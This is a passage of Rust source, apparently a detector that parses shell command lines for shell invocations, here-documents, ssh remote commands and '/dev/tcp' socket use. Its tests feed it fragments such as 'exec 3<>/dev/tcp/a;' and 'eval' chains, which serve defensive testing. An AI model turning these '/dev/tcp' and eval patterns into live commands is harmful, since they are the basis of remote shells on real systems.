        let name = norm_name(base(p));
        let device = |f: &str| f.starts_with("/dev/");
        match name.as_str() {
            "." | "source" => args.first().is_none_or(|f| device(f)),
            "xargs" => args.iter().any(|a| {
                is_shell(base(a)) || a.starts_with("{}") || matches!(base(a), "env" | "sudo")
            }),
            _ if is_shell(&name) => match code::shell(args) {
                Given::Script(f) => device(f),
                Given::Nothing => false,
                _ => true,
            },
            // `while read l; do $l; done`
            _ => {
                p.starts_with('$')
                    || code::given(&name, args).is_some_and(|(g, _)| g == Given::Input)
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::detect::extended::anything;

    #[test]
    fn what_stands_in_quotes_is_hidden_unless_a_shell_gets_it() {
        for (line, want) in [
            ("echo 'a | sh' | wc", "echo '______' | wc"),
            ("x \"é$(id)b\" y", "x \"_$(id)_\" y"),
            ("sh -c 'a | sh'; x 'b'", "sh -c 'a | sh'; x '_'"),
            ("eval 'a | sh'", "eval 'a | sh'"),
            ("echo 'never ends", "echo 'never ends"),
            ("a '' b", "a '' b"),
            ("'a' 'b' | \"c\"", "a '_' | c"),
            ("echo 'a | b' | sh", "echo 'a | b' | sh"),
            ("sh x 'a | b' && y", "sh x '_____' && y"),
            (
                "sh -c 'a \"$1\"' sh 'b | c'",
                "sh -c ' a \"__\"' sh '_____'",
            ),
            (
                "eval 'x '\"'\"'a | sh'\"'\"",
                "eval ' x '______''\"\"''\"\"",
            ),
            ("{ then eval 'a | sh'; }", "{ then eval 'a | sh'; }"),
            ("a='b | sh'; x \"$a\"", "a='______'; x \"__\""),
            ("a='b | sh'; eval \"$a\"", "a='b | sh'; eval \"$a\""),
            ("x $'a\\'b' c", "x $'____' c"),
            ("x <<E; y\na | 'b'\nE\nz", "x <<E; y\n________E\nz"),
            ("sh <<E\na | x 'b'\nE\nz", "sh <<E\na | x '_'\nE\nz"),
        ] {
            assert_eq!(without_text(line), want, "{}", line);
        }
    }

    #[test]
    fn the_line_of_a_shell() {
        for (line, want) in [
            ("sh -c id; id", Some("id; id")),
            ("bash -lc id", Some("id")),
            ("sh -c -- id", Some("id")),
            ("bash -eo pipefail -c id", Some("id")),
            ("bash /srv/x.sh -c id", None),
            ("bash --version", None),
            ("bash -i", Some("bash -i")),
            ("bash", None),
        ] {
            assert_eq!(of_shell(line), want, "{}", line);
        }
    }

    #[test]
    fn here_documents_are_input() {
        let of = |line: &str| {
            let all = split(line).into_iter().map(|s| {
                let words: Vec<&str> = s.words.iter().map(|w| w.text.as_str()).collect();
                words.join(" ")
            });
            all.collect::<Vec<_>>().join(" ; ")
        };
        for (line, want) in [
            ("cat <<E\nid\nE\nx", "cat <<E ; x"),
            ("cat << 'E' > y; x\nid `id` $(id)\nE", "cat << E > y ; x"),
            (
                "cat <<E\na $(id) \"b\" `who`\nE\nx",
                "cat <<E ; id ; who ; x",
            ),
            ("sh <<E\nid\nE\nx", "sh <<E ; id ; x"),
            ("cat <<E | sh -s a\nid\nE\nx", "cat <<E ; sh -s a ; id ; x"),
            ("cat <<E | grep sh\nid\nE", "cat <<E ; grep sh"),
            ("cat <<E\nit never ends", "cat <<E"),
            ("sh <<<'id'\nx", "sh <<<id ; x"),
        ] {
            assert_eq!(of(line), want, "{}", line);
        }
    }

    #[test]
    fn what_ssh_runs() {
        for (line, want) in [
            ("ssh web2 id -u", Some(" id -u")),
            ("ssh -4p 22 -oX=y -i k ann@web2 id", Some(" id")),
            ("ssh web2", Some("")),
            ("ssh -V", None),
            ("ssh -p", None),
        ] {
            assert_eq!(of_ssh(line), want, "{}", line);
        }
    }

    /// Anybody can start a program with such a line.
    #[test]
    fn any_line_is_read_in_time() {
        let all = |l: &str| {
            sockets(l);
            without_text(l);
            programs(l);
            of_shell(l);
            of_ssh(l);
        };
        anything::texts(include_str!("line.rs"), |_, t| all(t));
        for part in [
            "3<>/dev/tcp/",
            "exec 3<>/dev/tcp/a;",
            "$(",
            "{}>",
            "'",
            "}</dev/tcp/a;",
            "sh<<a\n",
            "a<<$(`\n",
            "sh;",
            "x>y|",
            "echo /dev/tcp/>y;./y;",
            "a='/dev/tcp/$a';eval $a;",
            "eval 'a' \"'b'\" ",
            "echo 'a'|x|",
            "then sh -c 'sh -c \"'",
            "a=/dev/tcp/;sh<$a$b;",
            "echo /dev/tcp/|sh|",
        ] {
            let began = std::time::Instant::now();
            all(&part.repeat(4096));
            let took = began.elapsed();
            assert!(
                took < std::time::Duration::from_secs(2),
                "{}: {:?}",
                part,
                took
            );
        }
    }
}
